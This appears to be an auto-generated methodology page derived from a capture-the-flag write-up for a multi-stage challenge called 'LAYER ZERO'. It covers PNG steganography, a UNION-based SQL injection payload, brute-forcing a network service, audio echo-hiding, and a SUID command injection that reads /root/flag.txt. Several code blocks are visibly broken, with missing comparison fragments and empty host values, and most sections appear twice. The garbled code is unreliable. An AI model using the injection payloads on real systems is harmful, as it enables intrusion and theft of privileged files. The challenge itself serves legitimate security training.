# LAYER ZERO

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D4198909CA432860`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: Misc/LAYER_ZERO/README.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/LAYER_ZERO/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** hard

## Description

"No matter where you go, everyone's connected."* A signal has been detected deep in the AETHER_NET. The Knights of the Eastern Calculus sealed four channels when Eiri Masami ascended. Each holds a fragment of Protocol Seven. Connect to the Wired. Read the Layers. Unlock the channels. Channels sealed: Layer 01 — CHANNEL_STATIC (she first connected in the static) Layer 03 — CHANNEL_KNIGHTS (the Knights speak in code) Layer 07 — CHANNEL_WIRED (she existed everywhere simultaneously) Layer 13 — CHANNEL_EIRI (he broadcast from beyond the Wired) Difficulty: Hard | Multi-stage | Unique per instance

## Concept

"No matter where you go, everyone's connected."* A signal has been detected deep in the AETHER_NET. The Knights of the Eastern Calculus sealed four channels when Eiri Masami ascended. Each holds a fragment of Protocol Seven. Connect to the Wired. Read the Layers. Unlock the channels. Channels sealed: Layer 01 — CHANNEL_STATIC (she first connected in the static) Layer 03 — CHANNEL_KNIGHTS (the Knights speak in code) Layer 07 — CHANNEL_WIRED (she existed everywhere simultaneously) Layer 13 — CHANNEL_EIRI (he broadcast from beyond the Wired) Difficulty: Hard | Multi-stage | Unique per instance

## Objective

Reproduce the documented solution for LAYER ZERO — Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Layer 01 — CHANNEL_STATIC (PNG steganography)
- Layer 03 — CHANNEL_KNIGHTS (SQLi + Vigenère)
- Layer 07 — CHANNEL_WIRED (state machine brute-force)
- Layer 13 — CHANNEL_EIRI (echo hiding)
- Layer 01 — CHANNEL_STATIC (PNG stego)
- Layer 07 — CHANNEL_WIRED (state machine)

## Tools

curl, netcat, python, file, git

## Phases

### analysis: Layer 01 — CHANNEL_STATIC (PNG steganography)

The file /home/lain/CHANNEL_STATIC/lain_signal.png hides data in the filter type byte of each scanline in the raw IDAT stream. Submit the decoded string: Server responds with token L01:xxxxxxxxxx.

```python
import struct, zlib

with open("lain_signal.png", "rb") as f:
    data = f.read()

# Collect IDAT chunks
pos, idat = 8, b""
while pos I", data[pos:pos+4])[0]
    ctype  = data[pos+4:pos+8]
    if ctype == b"IDAT":
        idat += data[pos+8:pos+8+length]
    pos += 12 + length

raw = zlib.decompress(idat)
row_size = 1 + 64 * 3  # 1 filter byte + 64 RGB pixels

# First 24 filter bytes encode 3 ASCII chars (8 bits each)
bits = [raw[i * row_size] for i in range(24)]
decoded = "".join(chr(int("".join(map(str, bits[i*8:(i+1)*8])), 2)) for i in range(3))
print(decoded)
```

**Expected:** SUBMIT

### analysis: Layer 03 — CHANNEL_KNIGHTS (SQLi + Vigenère)

UNION injection on the /search?q= endpoint: One member row has a Vigenère-encrypted access code. Decrypt with key KUDARANAI: Submit: /submit?code= Server responds with token L03:xxxxxxxxxx.

```python
def vigenere_decrypt(text, key):
    result, ki = [], 0
    for c in text.upper():
        if c.isalpha():
            shift = ord(key[ki % len(key)].upper()) - ord("A")
            result.append(chr((ord(c) - ord("A") - shift) % 26 + ord("A")))
            ki += 1
        else:
            result.append(c)
    return "".join(result)

plaintext = vigenere_decrypt(encrypted_code, "KUDARANAI")
```

**Expected:** /search?q=' UNION SELECT id,alias,rank,access_code,status FROM members--

### exploitation: Layer 07 — CHANNEL_WIRED (state machine brute-force)

The service expects a 4-word sequence. First two are fixed: PRESENT_DAY, PRESENT_TIME. Brute-force the last two:

```python
import socket, itertools

WORD3 = ["NAVI_LAYER_07", "PROTOCOL_SEVEN", "WIRED_ACCESS",
         "KNIGHTS_CODE", "EIRI_SYSTEM", "DEUS_NODE"]
WORD4 = ["CONNECT", "DESCEND", "MERGE", "ASCEND", "RESONATE", "DISSOLVE"]

for w3, w4 in itertools.product(WORD3, WORD4):
    with socket.create_connection((, 4242)) as s:
        s.sendall(b"PRESENT_DAY\n")
        s.sendall(b"PRESENT_TIME\n")
        s.sendall(f"{w3}\n".encode())
        s.sendall(f"{w4}\n".encode())
        resp = s.recv(1024).decode()
        if "L07:" in resp:
            print(f"Found: {w3} / {w4}")
            print(resp)
            break
```

### analysis: Layer 13 — CHANNEL_EIRI (echo hiding)

Stream 30 seconds of 16-bit mono PCM at 44100 Hz. Data is hidden via echo hiding: each 1024-sample segment has a 1-bit echo at delay D1=200 samples (bit=1) or D0=100 samples (bit=0). Submit the decoded code: Server responds with token L13:xxxxxxxxxx.

```python
import numpy as np
import socket

HOST = ""
pcm_data = b""
with socket.create_connection((HOST, 9001)) as s:
    while len(pcm_data)  ac[mid + D0] else "0")

code = "".join(chr(int("".join(bits[i*8:(i+1)*8]), 2)) for i in range(N_CHARS))
print(code)
```

**Expected:** SUBMIT

### privilege_escalation: LAYER_GOD — Ritual + SUID exploit

Submit all four tokens: The SUID binary /opt/protocol7/eiri_validator is unlocked. Exploit via command injection — the binary calls system() with unsanitised input:

```bash
nc  6660
```

**Expected:** RITUAL L01:xxxxxxxxxx L03:xxxxxxxxxx L07:xxxxxxxxxx L13:xxxxxxxxxx

### privilege_escalation: LAYER_GOD — Ritual + SUID exploit (command 2)

Submit all four tokens: The SUID binary /opt/protocol7/eiri_validator is unlocked. Exploit via command injection — the binary calls system() with unsanitised input:

```bash
/opt/protocol7/eiri_validator
$(cat /root/flag.txt)
```

**Expected:** RITUAL L01:xxxxxxxxxx L03:xxxxxxxxxx L07:xxxxxxxxxx L13:xxxxxxxxxx

### analysis: Layer 01 — CHANNEL_STATIC (PNG stego)

The PNG at /home/lain/CHANNEL_STATIC/lain_signal.png hides data in the filter type bytes — the first byte of each scanline in the raw IDAT stream. Submit the decoded string: Server responds with token L01:xxxxxxxxxx.

```python
import struct, zlib

with open("lain_signal.png", "rb") as f:
    data = f.read()

pos, idat = 8, b""
while pos I", data[pos:pos+4])[0]
    ctype  = data[pos+4:pos+8]
    if ctype == b"IDAT":
        idat += data[pos+8:pos+8+length]
    pos += 12 + length

raw      = zlib.decompress(idat)
row_size = 1 + 64 * 3          # 1 filter byte + 64×RGB pixels
# First 24 filter bytes encode 3 ASCII chars (8 bits each)
bits   = [raw[i * row_size] for i in range(24)]
decoded = "".join(chr(int("".join(map(str, bits[i*8:(i+1)*8])), 2)) for i in range(3))
```

**Expected:** SUBMIT

### analysis: Layer 03 — CHANNEL_KNIGHTS (SQLi + Vigenère)

The web service at port 8080 has a /search?q= endpoint vulnerable to UNION-based SQLi. One row contains a Vigenère-encrypted access code. Decrypt it with key KUDARANAI: Submit the plaintext to /submit?code=. Server responds with token L03:xxxxxxxxxx.

```python
def vigenere_decrypt(text, key):
    result, ki = [], 0
    for c in text.upper():
        if c.isalpha():
            shift = ord(key[ki % len(key)].upper()) - ord("A")
            result.append(chr((ord(c) - ord("A") - shift) % 26 + ord("A")))
            ki += 1
        else:
            result.append(c)
    return "".join(result)
```

**Expected:** /search?q=' UNION SELECT id,alias,rank,access_code,status FROM members--

### analysis: Layer 07 — CHANNEL_WIRED (state machine)

The service at port 4242 expects a 4-word sequence. The first two are fixed: PRESENT_DAY, PRESENT_TIME. Brute-force the last two from known word lists: Server responds with token L07:xxxxxxxxxx on success.

```python
WORD3 = ["NAVI_LAYER_07", "PROTOCOL_SEVEN", "WIRED_ACCESS",
         "KNIGHTS_CODE", "EIRI_SYSTEM", "DEUS_NODE"]
WORD4 = ["CONNECT", "DESCEND", "MERGE", "ASCEND", "RESONATE", "DISSOLVE"]

for w3, w4 in itertools.product(WORD3, WORD4):
    # try sequence: PRESENT_DAY → PRESENT_TIME → w3 → w4
```

### analysis: Layer 13 — CHANNEL_EIRI (echo hiding)

The service at port 9001 streams 30 seconds of 16-bit mono PCM at 44100 Hz. Data is hidden via echo hiding: a 1-bit echo at delay D1=200 (bit 1) or D0=100 (bit 0) is embedded in 1024-sample segments. Submit the decoded code: Server responds with token L13:xxxxxxxxxx.

```python
import numpy as np

# After streaming and collecting pcm_data:
samples = np.frombuffer(pcm_data, dtype=" ac[mid + D0] else "0")

code = "".join(chr(int("".join(bits[i*8:(i+1)*8]), 2)) for i in range(N_CHARS))
```

**Expected:** SUBMIT

### privilege_escalation: LAYER_GOD — Ritual + SUID exploit

Submit all four tokens to port 6660: On success, the SUID binary /opt/protocol7/eiri_validator is unlocked. Exploit it via command injection — the binary calls system() with unsanitised input:

```bash
/opt/protocol7/eiri_validator
# When prompted, enter:
$(cat /root/flag.txt)
```

**Expected:** RITUAL L01:xxxxxxxxxx L03:xxxxxxxxxx L07:xxxxxxxxxx L13:xxxxxxxxxx

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `Misc/LAYER_ZERO/README.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/LAYER_ZERO/README.md
- Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/LAYER_ZERO/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
